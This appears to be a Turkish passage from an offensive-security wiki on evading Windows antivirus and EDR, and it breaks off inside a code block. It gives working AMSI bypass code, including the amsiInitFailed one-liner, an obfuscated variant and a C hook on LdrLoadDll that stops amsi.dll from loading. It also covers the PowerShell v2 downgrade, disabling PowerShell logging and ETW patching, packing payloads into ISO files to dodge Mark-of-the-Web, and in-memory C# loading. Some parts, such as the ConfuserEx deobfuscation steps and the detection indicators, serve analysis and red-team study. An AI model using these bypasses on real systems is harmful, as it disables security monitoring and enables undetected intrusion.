AMSI başlatmasını başarısız olmaya zorlamak (amsiInitFailed), geçerli işlem için tarama başlatılmamasına neden olur. Bu yöntem ilk olarak [Matt Graeber](https://twitter.com/mattifestation) tarafından açıklandı ve Microsoft, yaygın kullanımını önlemek için bir imza geliştirdi.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

AMSI'yi geçerli PowerShell işlemi için kullanılamaz hâle getirmek tek satır PowerShell kodu gerektirdi. Elbette bu satırın kendisi de AMSI tarafından işaretlendi; dolayısıyla bu tekniği kullanmak için bazı değişiklikler yapmak gerekiyor.

İşte bu [Github Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db)'ten aldığım, değiştirilmiş bir AMSI atlatma yöntemi.

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Bu gönderi yayımlandığında bunun muhtemelen işaretleneceğini unutmayın; bu nedenle tespit edilmeden kalmayı planlıyorsanız hiçbir kod yayımlamamalısınız.

**Bellek Yamasını Değiştirme**

İlk olarak [@RastaMouse](https://twitter.com/_RastaMouse/) tarafından keşfedilen bu teknik, amsi.dll içindeki "AmsiScanBuffer" işlevinin (kullanıcı tarafından sağlanan girdiyi taramaktan sorumlu) adresini bulmayı ve işlevin E_INVALIDARG kodunu döndürmesini sağlayacak yönergelerle üzerine yazmayı içerir. Böylece gerçek taramanın sonucu 0 olur ve bu da temiz sonuç olarak yorumlanır.

> [!TIP]
> Daha ayrıntılı bir açıklama için lütfen [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) bölümünü okuyun.

PowerShell ile AMSI'yi atlamak için kullanılan başka birçok teknik de vardır; daha fazla bilgi edinmek için [**bu sayfaya**](basic-powershell-for-pentesters/index.html#amsi-bypass) ve [**bu depoya**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) göz atın.

### <span class="translation-source-anchor" id="amsiscanbuffer-patching-yerine-amsi-com-tarama-işaretçisini-yönlendirme"></span><span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>`AmsiScanBuffer` yaması yerine AMSI COM tarama işaretçisi yönlendirmesi

Başka bir süreç içi atlatma yöntemi, `AmsiScanBuffer` giriş noktasına dokunmaz. Bildirilen 64 bit .NET yükleyicisinde, CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec` kullanılarak bir AMSI COM nesnesi oluşturulur; `Marshal.GetIUnknownForObject()` arayüz işaretçisini verir ve `0x18` ofsetindeki vtable yuvası tarama çağrısı hedefi olarak kullanılır. Yükleyici, `Console.Clear()` için yerel işaretçiye küçük bir x64 saplaması yazar, `VirtualProtect()` altında bu vtable girdisini saplamaya yönlendirir ve ardından özgün sayfa korumasını geri yükler. Hem 64 bit işaretçi genişliği hem de beklenen COM yerleşimi ön koşuldur; bu, rastgele AMSI arayüzleri veya derlemeleri için genel bir ofset değildir. Daha önce gözlemlenen aşamalar [imzalı AppDomainManager yan yükleyici yüklemesi](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) ve [RESX serileştirmesinin kaldırılması](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Gözlemlenen saplama baytları `41 C7 00 01 00 00 00 33 C0 C3` şeklindedir: `r8` içindeki sonuç işaretçisine **1** yazar ve `eax` içinde **0** döndürür. Dolayısıyla, tarama sonucunun `AMSI_RESULT_CLEAN` (0) olduğu yönündeki bildirilen iddia, `S_OK` dönüş değerini çıktı enum değeriyle karıştırır. Belgelenen `AMSI_RESULT` sıralamasında **1** sonucu `AMSI_RESULT_NOT_DETECTED` değeridir; yine de algılama eşiğinin altındadır.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="amsidll-yüklenmesini-engelleyerek-amsiyi-engelleme-ldrloaddll-hook"></span><span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>amsi.dll yüklemesini engelleyerek AMSI'yi devre dışı bırakma (LdrLoadDll kancası)

AMSI yalnızca `amsi.dll` geçerli sürece yüklendikten sonra başlatılır. Sağlam ve dilden bağımsız bir atlatma yöntemi, istenen modül `amsi.dll` olduğunda hata döndüren bir kullanıcı modu kancasını `ntdll!LdrLoadDll` üzerine yerleştirmektir. Bunun sonucunda AMSI hiç yüklenmez ve bu süreçte hiçbir tarama gerçekleşmez.<sup>[[23]](#references)</sup>

Uygulama taslağı (x64 C/C++ sözde kodu):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Notlar
- PowerShell, WScript/CScript ve özel yükleyicilerde çalışır (aksi durumda AMSI'yi yükleyecek her şeyde).
- Uzun komut satırı izlerini önlemek için bunu stdin üzerinden betik göndermeyle eşleştirin (`PowerShell.exe -NoProfile -NonInteractive -Command -`).
- LOLBIN'ler üzerinden yürütülen yükleyicilerde kullanıldığı görülmüştür (ör. `regsvr32`'nin `DllRegisterServer`'ı çağırması).

**[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** aracı da AMSI'yi atlatan betikler oluşturur.
**[https://amsibypass.com/](https://amsibypass.com/)** aracı da AMSI'yi atlatan betikler oluşturur; imza algılamasından kaçınmak için rastgele kullanıcı tanımlı işlevler, değişkenler ve karakter ifadeleri kullanır, ayrıca PowerShell anahtar sözcüklerinin karakter büyüklüğünü rastgele değiştirir.

**Algılanan imzayı kaldırın**

Geçerli işlemin belleğindeki algılanan AMSI imzasını kaldırmak için **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** ve **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** gibi bir araç kullanabilirsiniz. Bu araç, geçerli işlemin belleğini AMSI imzası için tarar ve ardından imzayı NOP talimatlarıyla üzerine yazarak bellekten etkili bir şekilde kaldırır.

**AMSI kullanan AV/EDR ürünleri**

AMSI kullanan AV/EDR ürünlerinin listesini **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)** bölümünde bulabilirsiniz.

**PowerShell 2. sürümünü kullanın**
PowerShell 2. sürümünü kullanırsanız AMSI yüklenmez; böylece betiklerinizi AMSI tarafından taranmadan çalıştırabilirsiniz. Bunu şu şekilde yapabilirsiniz:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-günlük-kaydı"></span><span class="translation-source-anchor" id="ps-logging"></span>PS Günlüğü

PowerShell günlüğü, bir sistemde çalıştırılan tüm PowerShell komutlarını kaydetmenizi sağlayan bir özelliktir. Denetim ve sorun giderme açısından yararlı olabilir; ancak **tespit edilmekten kaçınmak isteyen saldırganlar için bir sorun da oluşturabilir**.

PowerShell günlüğünü atlatmak için aşağıdaki teknikleri kullanabilirsiniz:

- **PowerShell Transcription ve Module Logging'i devre dışı bırakın**: Bu amaçla [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) gibi bir araç kullanabilirsiniz.
- **PowerShell 2. sürümünü kullanın**: PowerShell 2. sürümünü kullanırsanız AMSI yüklenmez; böylece betiklerinizi AMSI tarafından taranmadan çalıştırabilirsiniz. Bunu şu şekilde yapabilirsiniz: `powershell.exe -version 2`
- **Yönetilmeyen bir PowerShell oturumu kullanın**: `powershell.exe`'yi başlatmadan PowerShell'i barındırmak için [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell)'i kullanın (Cobalt Strike'ın `powerpick` yaklaşımında olduğu gibi). Bu, özellikle `powershell.exe` işlemine bağlı denetimlerden kaçınır; ancak AMSI'yi, Script Block Logging'i veya diğer tüm PowerShell savunmalarını kendiliğinden devre dışı bırakmaz. Kapsam, çalışma zamanına ve ana bilgisayar uygulamasına bağlıdır.


## <span class="translation-source-anchor" id="obfuscation"></span>Gizleme

> [!TIP]
> Birçok gizleme tekniği verileri şifrelemeye dayanır. Bu, ikili dosyanın entropisini artırarak AV'lerin ve EDR'lerin dosyayı daha kolay algılamasına yol açar. Bu konuda dikkatli olun; şifrelemeyi yalnızca kodunuzun hassas olan veya gizlenmesi gereken belirli bölümlerine uygulamayı düşünebilirsiniz.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>ConfuserEx Koruması Uygulanmış .NET İkili Dosyalarının Gizlemesini Kaldırma

ConfuserEx 2 (veya ticari çatallarını) kullanan kötü amaçlı yazılımları analiz ederken, derleyicilerin ve korumalı alanların çalışmasını engelleyen çeşitli koruma katmanlarıyla karşılaşmak yaygındır.  Aşağıdaki iş akışı, daha sonra dnSpy veya ILSpy gibi araçlarda C#'a dönüştürülebilecek, **orijinale yakın IL'yi güvenilir biçimde geri yükler** .<sup>[[10]](#references)</sup>

1.  Kurcalama önleme korumasını kaldırma – ConfuserEx tüm *yöntem gövdelerini* şifreler ve bunların şifresini *modülün* statik kurucusunda (`<Module>.cctor`) çözer.  Ayrıca PE sağlama toplamını yamalayarak, yapılan herhangi bir değişikliğin ikili dosyanın çökmesine neden olmasını sağlar.  Şifrelenmiş meta veri tablolarını bulmak, XOR anahtarlarını kurtarmak ve temiz bir derleme dosyası yeniden yazmak için **AntiTamperKiller** 'ı kullanın:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Çıktı, kendi açma aracınızı oluştururken işe yarayabilecek 6 kurcalama önleme parametresini (`key0-key3`, `nameHash`, `internKey`) içerir.

2.  Sembol / kontrol akışı kurtarma – *temiz* dosyayı **de4dot-cex** 'e (ConfuserEx'i tanıyan bir de4dot çatalı) verin.
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Bayraklar:
     • `-p crx` – ConfuserEx 2 profilini seçer
     • de4dot, kontrol akışı düzleştirmesini geri alır; özgün ad alanlarını, sınıfları ve değişken adlarını geri yükler ve sabit dizelerin şifresini çözer.

3.  Vekil çağrıları kaldırma – ConfuserEx, derlemeyi daha da zorlaştırmak için doğrudan yöntem çağrılarını hafif sarmalayıcılarla (diğer adıyla *vekil çağrıları*) değiştirir. Bunları **ProxyCall-Remover** ile kaldırın:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Bu adımdan sonra opak sarmalayıcı işlevler (`Class8.smethod_10`, …) yerine `Convert.FromBase64String` veya `AES.Create()` gibi normal .NET API’leri görmelisiniz.

4.  Elle temizleme – ortaya çıkan ikili dosyayı dnSpy altında çalıştırın; *gerçek* yükü bulmak için büyük Base64 veri bloklarını veya `RijndaelManaged`/`TripleDESCryptoServiceProvider` kullanımlarını arayın. Kötü amaçlı yazılım bunu çoğu zaman `<Module>.byte_0` içinde başlatılan TLV kodlu bir bayt dizisi olarak saklar.

Yukarıdaki zincir, kötü amaçlı örneği çalıştırmaya gerek **kalmadan** yürütme akışını geri yükler; çevrimdışı bir iş istasyonunda çalışırken kullanışlıdır.

> 🛈  ConfuserEx, örnekleri otomatik olarak önceliklendirmek için IOC olarak kullanılabilen `ConfusedByAttribute` adlı özel bir öznitelik üretir.

#### <span class="translation-source-anchor" id="one-liner"></span>Tek satırlık komut
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: C# kod gizleyici**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Bu projenin amacı, [LLVM](http://www.llvm.org/) derleme araç takımının; [kod gizleme](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) ve kurcalamaya karşı koruma yoluyla yazılım güvenliğini artırabilen açık kaynaklı bir çatalını sunmaktır.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator, herhangi bir harici araç kullanmadan ve derleyiciyi değiştirmeden, derleme zamanında gizlenmiş kod üretmek için `C++11/14` dilinin nasıl kullanılabileceğini gösterir.
- [**obfy**](https://github.com/fritzone/obfy): Uygulamayı kırmak isteyen kişinin işini biraz daha zorlaştıracak, C++ şablon metaprogramlama çerçevesi tarafından oluşturulan gizlenmiş işlemler katmanı ekler.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz)**:** Alcatraz; .exe, .dll ve .sys dahil olmak üzere çeşitli PE dosyalarını gizleyebilen bir x64 ikili dosya gizleyicisidir.
- [**metame**](https://github.com/a0rtega/metame): Metame, keyfi yürütülebilir dosyalar için basit bir metamorfik kod motorudur.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator, ROP (dönüş odaklı programlama) kullanarak LLVM destekli diller için ayrıntılı bir kod gizleme çerçevesidir. ROPfuscator, normal talimatları ROP zincirlerine dönüştürerek bir programı assembly kodu düzeyinde gizler ve böylece olağan denetim akışı anlayışımızı boşa çıkarır.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt, Nim ile yazılmış bir .NET PE şifreleyicisidir.
- [**inceptor**](https://github.com/klezVirus/inceptor)**:** Inceptor, mevcut EXE/DLL dosyalarını kabuk koduna dönüştürüp ardından yükleyebilir.

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>LLVM derleyicisi yardımıyla işlev başına kendini maskeleme

Değiştirilmiş bir LLVM X86 arka ucu, implantın tamamını yalnızca uyku sırasında maskelemek yerine seçili işlevleri etkin olmadıkları sürece XOR ile maskelenmiş halde tutabilir. Function Peekaboo PoC, demangle edilmiş adları tarayarak `REG_` içerenleri seçer, son makine kodunun çevresine konumdan bağımsız giriş/çıkış saplamaları ekler ve `.text` bölümünde paylaşılan tek bir maskeleme işleyicisi üretir; kaynak düzeyindeki imzalar ve Windows x64 çağrı kuralı değişmeden kalır.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Arka uçta denetim akışı dönüşümü

Dönüşümün **üretilen her dönüş talimatını** kapsaması ve x86 yerleşiminin tam olarak bilinmesi gerektiğinden, bu işlem talimat seçimi ve optimizasyon sonrasında yapılmalıdır. Emisyon öncesi bir `MachineFunctionPass`, son `MachineInstr::isReturn()` talimatını bulur ve siler; böylece son yol eklenen epilog bölümüne düşer. Daha önceki dönüş talimatlarını ise `JMP_1 handler` ile değiştirir. Her dönüşten önce derleyicinin ürettiği yığın/çerçeve temizleme talimatlarını koruyun; yalnızca dönüş talimatının kendisini yönlendirin.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` ve `emitFunctionBodyEnd()` fonksiyon başına düşen yardımcı kodları üretirken, `emitEndOfAsmFile()` işleyiciyi üretir. Yayım aşamaları arasında paylaşılan semboller, önsözdeki bir dallanmanın daha sonra gelen sonsöze hedeflenmesini sağlar; elle bir yakın `je` üretirken `0F 84` baytlarının ardından dört baytlık MC ifadesi `target - address_after_je` yazılır. İşleyiciye yönelik çağrılar ve atlamalar bunun yerine `MCInst` nesneleri (`CALL64pcrel32` ve `JMP_1`) olarak üretilebilir. Bir geçiş, hiçbir değişiklik yapmadığı seçilmemiş bir işlev için `false` döndürmelidir; PoC bu durumda yanlışlıkla `true` döndürür.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-ve-pre-crt-initialization"></span><span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Meta veriler ve CRT öncesi başlatma

PoC, bir XOR anahtarını ve yükleyici tarafından yeniden konumlandırılmış bir işlev işaretçisi ile çalışma zamanı uzunluğunu içeren 16 baytlık kayıtları `.funcmeta` içine yerleştirir. C alanı `uint32_t` olsa da işleyici, kayıt içindeki `+8` ofsetinde bir QWORD'a erişerek uzunluğu ve dolgu baytlarını tüketir ve kayıtlar arasında `0x10` bayt ilerler. PE bölüm adları yalnızca sekiz bayt yer kaplar; bu nedenle çalışma zamanı araması `.funcmet` adını görür. Harici bir yamalayıcı, yürütülebilir bir `.stub` ekler, eski giriş noktası RVA'sını bu yardımcı koda kaydeder ve `AddressOfEntryPoint` değerini değiştirir; PIC yardımcı kodu görüntü tabanını `gs:[0x60]` → `[PEB+0x10]` üzerinden alır, PE32+ içe aktarımlarını tarayarak önceden içe aktarılmış bir `VirtualProtect` işlevini çözümler ve CRT'den önce çalışır.<sup>[[38]](#references)[[39]](#references)</sup>

Başlatma, `gs:[0xE8]` konumuna bir sentinel değeri yazar ve tüm meta veri işlevlerini çağırır. Kalıcı olarak okunabilir önsözü, işlev başlangıcını `gs:[0xF0]` konumuna kaydeder, sentinel değerini algılar ve henüz çözülmemiş gövdeyi atlar. Ardından sonsöz `call handler` kullanır; işleyici 13 yazmacı (`0x68` bayt) kaydettikten sonra, `[rsp+0x68]` konumundaki dönüş adresi dönüştürülmüş işlevin sonunu gösterir; böylece `end - start` değeri meta veri kaydına yazılabilir. Tüm gövdeler maskelendikten sonra yardımcı kod sentinel değerini temizler ve `ImageBase + original_entry_point_RVA` adresine atlar.<sup>[[38]](#references)[[39]](#references)</sup>

Normal bir çağrı sırasında önsöz, gövdenin kodunu çözmek için aynı simetrik işleyiciyi çağırır. Son yol eklenmiş sonsöze düşerken, daha önceki her dönüş doğrudan paylaşılan işleyiciye atlar. Normal sonsözde de `call` yerine `jmp handler` kullanılır; böylece yeniden maskelemenin ardından işleyicinin `ret` komutu özgün çağıranın dönüş adresini tüketir ve işlev sonucunu `RAX` yazmacında korur.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-ve-analiz-göstergeleri"></span><span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Maskeleme ilkeli ve analiz göstergeleri

İşleyici geçerli kaydı bulur, sabit ve görünür önsözü (bu derlemede `0x46` bayt) atlar, kalan kısmın korumasını `PAGE_EXECUTE_READWRITE` olarak değiştirir, düşük anahtar baytını kullanarak baytları tek tek XOR'lar ve ardından korumayı `PAGE_EXECUTE_READ` olarak ayarlar. Dolayısıyla aynı döngü girişte kodu çözer, her normal çıkışta ise kodlar.<sup>[[38]](#references)[[39]](#references)</sup>

Bu tasarımın güçlü göstergeleri şunlardır:<sup>[[38]](#references)[[39]](#references)</sup>

- yürütülebilir bir `.stub` içindeki giriş noktası ve bir anahtar ile yeniden konumlandırılmış `.text` işaretçilerini barındıran `.funcmet` bölümü;
- CRT öncesinde PEB, içe aktarma tablosu ve bölüm tablosunun ayrıştırılması, ardından her meta veri işaretçisi üzerinden yapılan çağrılar;
- birbirinin aynısı olan `call`/`pop` PIC önsözleri ve tek bir işleyiciye yönlendirilen çok sayıda dönüş noktası;
- `gs:[0xE8]`, `gs:[0xF0]` ve `gs:[0xF8]` konumlarına yazma işlemlerinin ardından tekrarlanan `VirtualProtect` geçişleri ve görüntü destekli yürütülebilir sayfalara bayt bayt XOR yazma işlemleri gerçekleştirilir.

Bu, kriptografik koruma değil, bellek tarayıcılarından kaçınmadır: yamalanmış dosya hâlâ özgün, açık gövdeyi içerir ve hata ayıklayıcı `VirtualProtect` üzerinde veya XOR döngüsünde durup etkin işlevin dökümünü alabilir. Tek baytlı XOR, okunabilir meta veriler ve sabit `0x46` sınırı da çevrimdışı kurtarmayı kolaylaştırır.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> PoC'deki TEB yuvaları iş parçacığına özgüdür, ancak değiştirilmiş kod sayfaları süreç genelindedir. Bu nedenle eşzamanlı veya özyinelemeli girişler, başka bir çağrı yürütülürken komutların yeniden açılıp kapanmasına yol açabilir; istisnalar ve yerel olmayan çıkışlar da yeniden maskelemenin atlanmasına neden olabilir. Sağlam bir uygulama geçişleri eşzamanlamalı, `lpflOldProtect` aracılığıyla döndürülen gerçek koruma değerini geri yüklemeli, sabit kodlanmış saplama uzunluklarından kaçınmalı, x64 yığın hizalaması açısından hem `call` hem de `jmp` yollarını denetlemeli ve yürütülebilir baytları yeniden yazdıktan sonra `FlushInstructionCache` çağrısı yapmalıdır. Microsoft, yürütülebilir kod değiştirildiğinde komut önbelleği tutarlılığının sağlanmasından açıkça çağıranı sorumlu tutar.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen ve MoTW

İnternetten bazı yürütülebilir dosyaları indirip çalıştırırken bu ekranı görmüş olabilirsiniz.

Microsoft Defender SmartScreen, son kullanıcıyı potansiyel olarak kötü amaçlı uygulamaları çalıştırmaya karşı korumayı amaçlayan bir güvenlik mekanizmasıdır.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen çoğunlukla itibar temelli bir yaklaşımla çalışır; yani nadiren indirilen uygulamalar SmartScreen'i tetikler ve böylece son kullanıcı uyarılır ve dosyayı çalıştırması engellenir (ancak Daha fazla bilgi -> Yine de çalıştır seçeneğine tıklayarak dosya yine de çalıştırılabilir).

**MoTW** (Web İşareti), Zone.Identifier adlı bir [NTFS Alternatif Veri Akışı](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) olup internetten dosya indirildiğinde, dosyanın indirildiği URL ile birlikte otomatik olarak oluşturulur.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>İnternetten indirilen bir dosyanın Zone.Identifier ADS'sinin kontrol edilmesi.</p></figcaption></figure>

> [!TIP]
> Güvenilir bir imzalama sertifikasıyla imzalanmış yürütülebilir dosyaların SmartScreen'i **tetiklemeyeceğini** **unutmayın**.

Yüklerinize Web İşareti eklenmesini önlemenin çok etkili bir yolu, onları ISO gibi bir tür kapsayıcıya koymaktır. Bunun nedeni, Web İşareti'nin (MOTW) **NTFS olmayan** birimlere **uygulanamamasıdır** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/), Web İşareti'nden kaçınmak için yükleri çıktı kapsayıcılarına paketleyen bir araçtır.

Örnek kullanım:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

[PackMyPayload](https://github.com/mgeeky/PackMyPayload/) kullanarak yükleri ISO dosyalarına paketleyip SmartScreen'in nasıl atlatılabileceğini gösteren bir demo:

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Windows için Olay İzleme (ETW), uygulamaların ve sistem bileşenlerinin **olayları günlüğe kaydetmesini** sağlayan güçlü bir Windows günlükleme mekanizmasıdır. Bununla birlikte, güvenlik ürünleri tarafından kötü amaçlı etkinlikleri izlemek ve tespit etmek için de kullanılabilir.

AMSI'nin devre dışı bırakılmasına (atlatılmasına) benzer şekilde, kullanıcı alanındaki sürecin **`EtwEventWrite`** işlevinin hiçbir olay günlüğe kaydetmeden hemen dönmesini sağlamak da mümkündür. Bu, işlevin bellekte yamalanarak hemen dönmesinin sağlanmasıyla yapılır ve böylece söz konusu süreç için ETW günlüklemesi etkili biçimde devre dışı bırakılır.

Daha fazla bilgiyi **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) ve [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)** adreslerinde bulabilirsiniz.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>C# Derleme Yansıması

C# ikililerini belleğe yükleme uzun zamandır biliniyor ve AV'ye yakalanmadan istismar sonrası araçlarınızı çalıştırmanın hâlâ çok etkili bir yolu.

Yük, diske dokunulmadan doğrudan belleğe yükleneceği için yalnızca tüm süreç için AMSI'yi yamalamamız gerekecek.

Çoğu C2 çerçevesi (sliver, Covenant, metasploit, CobaltStrike, Havoc vb.) C# derlemelerini doğrudan bellekte çalıştırma olanağı zaten sunar, ancak bunu yapmanın farklı yolları vardır:

- **Çatalla\&Çalıştır**

**Yeni bir kurban süreç başlatmayı**, istismar sonrası kötü amaçlı kodunuzu bu yeni sürece enjekte etmeyi, kötü amaçlı kodunuzu çalıştırmayı ve işiniz bittiğinde yeni süreci sonlandırmayı içerir. Bu yöntemin hem avantajları hem de dezavantajları vardır. Fork and run yönteminin avantajı, yürütmenin Beacon implant sürecimizin **dışında** gerçekleşmesidir. Bu, istismar sonrası eylemimizde bir şeyler ters giderse veya yakalanırsak **çok daha yüksek bir olasılık** bulunduğu, yani **implantımızın hayatta kaldığı** anlamına gelir. Dezavantajı ise **Davranışsal Tespitler** tarafından **yakalanma olasılığınızın daha yüksek** olmasıdır.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Satır içi**

Bu yöntem, istismar sonrası kötü amaçlı kodun **kendi sürecine** enjekte edilmesiyle ilgilidir. Böylece yeni bir süreç oluşturup AV'ye taratmanız gerekmez; ancak dezavantajı, yükünüzün yürütülmesi sırasında bir şeyler ters giderse çökebileceği için **işaretçinizi kaybetme olasılığınızın** **çok daha yüksek** olmasıdır.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> C# derlemelerini yükleme hakkında daha fazla bilgi edinmek isterseniz bu makaleye göz atın: [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) ve InlineExecute-Assembly BOF'larına ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

C# derlemelerini **PowerShell'den** de yükleyebilirsiniz; [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) ve [S3cur3th1sSh1t'in videosuna](https://www.youtube.com/watch?v=oe11Q-3Akuk) göz atın.

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>.NET araçlarının NativeAOT WebAssembly ile yeniden paketlenmesi (WasmForge)

Normal `execute-assembly` teknikleri, tanınabilir MSIL'i korur ve sonunda bir CLR başlatır. **WasmForge** bunun yerine yürütme altyapısını değiştirir: Bir C# projesini deneysel NativeAOT-LLVM WASI hedefine taşır, önceden WebAssembly'ye derler ve bu modülü Wazero tabanlı bir Windows PE ana bilgisayarına gömer. Ortaya çıkan süreç hedefin CLR, JIT veya `dotnet` ana bilgisayarına ihtiyaç duymaz; bu nedenle yalnızca yönetilen derleme adlarına, CLR yüklemesine, AMSI'ye veya .NET ETW'ye dayanan kuralların doğrudan görünürlüğü ortadan kalkar. Bu, bir kaçınma/paketleme tekniğidir; ayrıcalık sınırını aşmaz: konuk, özgün aracın izinlerini ve gözlemlenebilir işletim sistemi davranışını korur.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>C# projesi derleme

Önerilen derleme yolu, .NET 10 SDK'sını, NativeAOT-LLVM iş yükünü, WASI SDK 24.0'ı, bağlayıcıyı ve imzalama bağımlılıklarını içerdiği için projenin Docker ortamıdır. Bir `.csproj` dosyası otomatik olarak algılanır; tek adımlı derleme geçişi, uyumluluk yamalarını, WASM derlemesini, PE oluşturmayı ve imzalamayı gerçekleştirir.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
